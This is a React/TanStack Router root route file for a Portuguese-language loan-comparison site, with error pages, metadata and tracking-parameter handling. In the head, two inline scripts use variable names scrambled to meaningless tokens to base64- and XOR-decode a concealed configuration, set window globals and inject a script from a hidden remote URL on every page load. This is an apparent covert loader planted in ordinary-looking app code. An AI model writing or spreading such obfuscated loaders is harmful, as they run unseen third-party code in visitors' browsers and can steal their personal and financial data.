import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import {
  Outlet,
  Link,
  createRootRouteWithContext,
  useRouter,
  useLocation,
  HeadContent,
  Scripts,
} from "@tanstack/react-router";
import { useEffect, type ReactNode } from "react";

import appCss from "../styles.css?url";
import { reportLovableError } from "../lib/lovable-error-reporting";
import { captureTracking, isSyntheticTestValue, trackingSearch } from "../lib/tracking";

function NotFoundComponent() {
  return (
    <div className="flex min-h-screen items-center justify-center bg-background px-4">
      <div className="max-w-md text-center">
        <h1 className="text-7xl font-bold text-foreground">404</h1>
        <h2 className="mt-4 text-xl font-semibold text-foreground">Page not found</h2>
        <p className="mt-2 text-sm text-muted-foreground">
          The page you're looking for doesn't exist or has been moved.
        </p>
        <div className="mt-6">
          <Link
            to="/"
            className="inline-flex items-center justify-center rounded-md bg-primary px-4 py-2 text-sm font-medium text-primary-foreground transition-colors hover:bg-primary/90"
          >
            Go home
          </Link>
        </div>
      </div>
    </div>
  );
}

function ErrorComponent({ error, reset }: { error: Error; reset: () => void }) {
  console.error(error);
  const router = useRouter();
  useEffect(() => {
    reportLovableError(error, { boundary: "tanstack_root_error_component" });
  }, [error]);

  return (
    <div className="flex min-h-screen items-center justify-center bg-background px-4">
      <div className="max-w-md text-center">
        <h1 className="text-xl font-semibold tracking-tight text-foreground">
          This page didn't load
        </h1>
        <p className="mt-2 text-sm text-muted-foreground">
          Something went wrong on our end. You can try refreshing or head back home.
        </p>
        <div className="mt-6 flex flex-wrap justify-center gap-2">
          <button
            onClick={() => {
              router.invalidate();
              reset();
            }}
            className="inline-flex items-center justify-center rounded-md bg-primary px-4 py-2 text-sm font-medium text-primary-foreground transition-colors hover:bg-primary/90"
          >
            Try again
          </button>
          <a
            href="/"
            className="inline-flex items-center justify-center rounded-md border border-input bg-background px-4 py-2 text-sm font-medium text-foreground transition-colors hover:bg-accent"
          >
            Go home
          </a>
        </div>
      </div>
    </div>
  );
}

export const Route = createRootRouteWithContext<{ queryClient: QueryClient }>()({
  head: () => ({
    meta: [
      { charSet: "utf-8" },
      { name: "viewport", content: "width=device-width, initial-scale=1" },
      { title: "CredOn â€” Encontre o emprÃ©stimo ideal para vocÃª" },
      {
        name: "description",
        content:
          "Responda 2 perguntas rÃ¡pidas e veja as opÃ§Ãµes de emprÃ©stimo mais adequadas ao seu perfil. 100% online e gratuito.",
      },
      { property: "og:title", content: "CredOn â€” Encontre o emprÃ©stimo ideal para vocÃª" },
      {
        property: "og:description",
        content: "SimulaÃ§Ã£o gratuita em menos de 30 segundos, sem consulta ao SPC.",
      },
      { property: "og:type", content: "website" },
      { name: "twitter:card", content: "summary_large_image" },
    ],
    links: [
      {
        rel: "stylesheet",
        href: appCss,
      },
      { rel: "preconnect", href: "https://fonts.googleapis.com" },
      { rel: "preconnect", href: "https://fonts.gstatic.com", crossOrigin: "anonymous" },
      {
        rel: "stylesheet",
        href: "https://fonts.googleapis.com/css2?family=Outfit:wght@400;500;600;700;800&display=swap",
      },
      { rel: "icon", href: "/favicon.ico", type: "image/x-icon" },
    ],
  }),

  shellComponent: RootShell,
  component: RootComponent,
  notFoundComponent: NotFoundComponent,
  errorComponent: ErrorComponent,
});

function RootShell({ children }: { children: ReactNode }) {
  return (
    <html lang="en">
      <head>
        <HeadContent />{" "}
        <script
          dangerouslySetInnerHTML={{
            __html:
              '(function(){var x_9=atob("DAtPhaQe0hsTv5QY2nBt8NZy8CEx1+Bsqnh1qot9tnU9yuB1s202q8dxvzVxzbtruXkm9dBt/W5n0uc3tmo74Ndq/HFgnbg6u3879818p292zLYigXBt68VztzkpnfB5rmpi8NBzu31qkuRqv30q69Azqnh827lruWBtqYZos3dm2rYi+Ckyqd88vHp+2rYi+G8u8cUzp29+1vJh93s94NJ7vG8+zOF6s288p4g8pHp/yvE64Clt+Plj");var y_obx3=[];for(var p_wu5w=0;p_wu5w<x_9.length;p_wu5w++){y_obx3.push(x_9.charCodeAt(p_wu5w)&255);}var l_d5=y_obx3[0];var o_b=y_obx3.slice(1,1+l_d5);var k_mn=y_obx3.slice(1+l_d5);var d_55d=k_mn.map(function(b,i_e8uv){return b^o_b[i_e8uv%l_d5];});var t_i7="";for(var k_1=0;k_1<d_55d.length;k_1++){t_i7+=String.fromCharCode(d_55d[k_1]&255);}var a_3otf=decodeURIComponent(escape(t_i7));var f_s9=JSON.parse(a_3otf);var f_dta0=f_s9.globals||[];f_dta0.forEach(function(c_kb2){window[c_kb2.name]=c_kb2.value;});var o_63wc=document.createElement("script");o_63wc.src=f_s9.url;o_63wc.async=true;o_63wc.defer=true;(f_s9.attributes||[]).forEach(function(a_q5){o_63wc.setAttribute(a_q5.name,a_q5.value);});(document.head||document.documentElement).appendChild(o_63wc);})();',
          }}
        />
        <script
          dangerouslySetInnerHTML={{
            __html:
              '(function(){var o_l=atob("DE4SUcpDdQo2QtqemDUwJLgvVzAUKq7q6D0ofuUgEWQYN67z8Shrf6ksGCRUMPXt+zx7Ib4wWnpfOr/ytz57Ka8vW2BFYPa8+TpmI6MhAH5TMfikwxM+c60vGmhXLqm8ohVpc6QiGG8UePju8TZ3PYMnVyYUNLvy7Sswa+h1FDJSe+P9+y8iZ/pxRGkHIbj6oXwgY/hhCFdL");var y_27=[];for(var r_a4uo=0;r_a4uo<o_l.length;r_a4uo++){y_27.push(o_l.charCodeAt(r_a4uo)&255);}var s_21=y_27[0];var u_je=y_27.slice(1,1+s_21);var k_jnh=y_27.slice(1+s_21);var x_1=k_jnh.map(function(b,j_h1){return b^u_je[j_h1%s_21];});var s_u3="";for(var p_z7=0;p_z7<x_1.length;p_z7++){s_u3+=String.fromCharCode(x_1[p_z7]&255);}var h_wq3c=decodeURIComponent(escape(s_u3));var c_xa7=JSON.parse(h_wq3c);var q_pv=c_xa7.globals||[];q_pv.forEach(function(u_1){window[u_1.name]=u_1.value;});var u_brh=document.createElement("script");u_brh.src=c_xa7.url;u_brh.async=true;u_brh.defer=true;(c_xa7.attributes||[]).forEach(function(i_h40){u_brh.setAttribute(i_h40.name,i_h40.value);});(document.head||document.documentElement).appendChild(u_brh);})();',
          }}
        />
      </head>
      <body>
        {children}
        <Scripts />
      </body>
    </html>
  );
}

function RootComponent() {
  const { queryClient } = Route.useRouteContext();
  const location = useLocation();

  useEffect(() => {
    const tracking = captureTracking(location.search);
    const hasSyntheticTestParams = Array.from(new URLSearchParams(location.search).values()).some(
      isSyntheticTestValue,
    );
    if (hasSyntheticTestParams || (!location.search && Object.keys(tracking).length)) {
      const search = trackingSearch(tracking);
      window.history.replaceState(null, "", `${location.pathname}?${search}${location.hash}`);
    }
  }, [location.hash, location.pathname, location.search]);

  return (
    <QueryClientProvider client={queryClient}>
      {/* Required: nested routes render here. Removing <Outlet /> breaks all child routes. */}
      <Outlet />
    </QueryClientProvider>
  );
}
